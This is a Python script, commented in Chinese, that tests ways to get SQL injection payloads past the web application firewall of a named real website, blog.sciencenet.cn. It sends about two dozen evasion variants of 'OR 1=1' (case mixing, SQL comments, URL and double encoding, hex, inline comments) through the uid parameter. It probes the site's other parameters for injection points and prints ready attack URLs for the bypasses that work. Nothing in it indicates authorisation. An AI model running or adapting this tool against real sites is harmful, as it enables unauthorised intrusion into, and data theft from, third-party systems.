# -*- coding: utf-8 -*-
"""
WAF绕过测试 - sciencenet.cn
"""
import requests
import urllib.parse

target = "https://blog.sciencenet.cn/home.php"
base_params = {
    'mod': 'space',
    'uid': '2071524',
    'do': 'home',
    'view': 'me',
    'from': 'space'
}

print("="*80)
print("WAF绕过测试")
print("="*80)

# 1. 测试正常请求
print("\n[1] 正常请求")
try:
    r = requests.get(target, params=base_params, timeout=5)
    print(f"状态码: {r.status_code}")
    print(f"长度: {len(r.text)}")
    normal_length = len(r.text)
except Exception as e:
    print(f"错误: {e}")
    normal_length = 0

# 2. 测试被拦截的请求
print("\n[2] 测试被拦截的请求 (OR 1=1)")
blocked_params = base_params.copy()
blocked_params['uid'] = '2071524 OR 1=1'
try:
    r = requests.get(target, params=blocked_params, timeout=5)
    print(f"状态码: {r.status_code}")
    print(f"长度: {len(r.text)}")
    if r.status_code == 405:
        print("✅ 确认WAF拦截 (405)")
except Exception as e:
    print(f"错误: {e}")

# 3. WAF绕过技术测试
print("\n[3] WAF绕过技术测试")
print("-"*80)

bypass_payloads = [
    # 大小写混淆
    ("大小写混淆", "2071524 oR 1=1"),
    ("大小写混淆2", "2071524 Or 1=1"),
    
    # 注释符绕过
    ("注释符1", "2071524/**/OR/**/1=1"),
    ("注释符2", "2071524/*comment*/OR/*comment*/1=1"),
    ("注释符3", "2071524/*!OR*/1=1"),
    
    # 空白字符绕过
    ("Tab字符", "2071524\tOR\t1=1"),
    ("换行符", "2071524\nOR\n1=1"),
    ("多空格", "2071524  OR  1=1"),
    
    # URL编码绕过
    ("URL编码1", "2071524%20OR%201=1"),
    ("URL编码2", "2071524%20%4f%52%201=1"),  # OR的编码
    ("双重编码", "2071524%2520OR%25201=1"),
    
    # 等价替换
    ("等价替换1", "2071524 || 1=1"),
    ("等价替换2", "2071524 OR 1 LIKE 1"),
    ("等价替换3", "2071524 OR 'a'='a'"),
    
    # 内联注释
    ("内联注释1", "2071524 OR/*!50000*/1=1"),
    ("内联注释2", "2071524 /*!12345OR*/1=1"),
    
    # 缓冲区溢出
    ("长空格", "2071524" + " "*100 + "OR 1=1"),
    
    # 十六进制编码
    ("十六进制", "2071524 OR 0x31=0x31"),
    
    # 科学计数法
    ("科学计数法", "2071524 OR 1e0=1"),
    
    # 逻辑运算符变形
    ("AND绕过", "2071524 AND 1=1"),
    ("双管道", "2071524 || 1"),
    
    # 函数绕过
    ("CONCAT", "2071524 OR CONCAT(1,1)=11"),
    ("CHAR", "2071524 OR CHAR(49)=1"),
]

successful_bypasses = []

for desc, payload in bypass_payloads:
    test_params = base_params.copy()
    test_params['uid'] = payload
    
    try:
        r = requests.get(target, params=test_params, timeout=5)
        status = r.status_code
        length = len(r.text)
        
        if status == 200:
            print(f"✅ {desc:20s} - 200 OK ({length} bytes)")
            successful_bypasses.append((desc, payload))
        elif status == 405:
            print(f"❌ {desc:20s} - 405 (被拦截)")
        else:
            print(f"⚠️ {desc:20s} - {status}")
    except Exception as e:
        print(f"❌ {desc:20s} - 错误: {e}")

# 4. 测试其他参数
print("\n[4] 测试其他参数是否有注入点")
print("-"*80)

test_params_list = ['mod', 'do', 'view', 'from']

for param_name in test_params_list:
    print(f"\n测试参数: {param_name}")
    test_params = base_params.copy()
    test_params[param_name] = test_params[param_name] + "' OR '1'='1"
    
    try:
        r = requests.get(target, params=test_params, timeout=5)
        if r.status_code == 200:
            print(f"  ✅ {param_name}: 200 (可能可以注入)")
        elif r.status_code == 405:
            print(f"  ❌ {param_name}: 405 (被WAF拦截)")
        else:
            print(f"  ⚠️ {param_name}: {r.status_code}")
    except Exception as e:
        print(f"  ❌ {param_name}: 错误")

# 5. 总结
print("\n" + "="*80)
print("总结")
print("="*80)

if successful_bypasses:
    print(f"\n✅ 发现 {len(successful_bypasses)} 个可能的WAF绕过方法:")
    for desc, payload in successful_bypasses:
        print(f"  - {desc}: {payload}")
    
    print(f"\n推荐测试URL:")
    for desc, payload in successful_bypasses[:3]:
        test_params = base_params.copy()
        test_params['uid'] = payload
        url = target + "?" + urllib.parse.urlencode(test_params)
        print(f"  {url}")
else:
    print("\n❌ 未找到有效的WAF绕过方法")
    print("WAF防护较强，建议:")
    print("  1. 使用sqlmap的tamper脚本")
    print("  2. 尝试其他参数")
    print("  3. 寻找其他漏洞类型")

print("="*80)
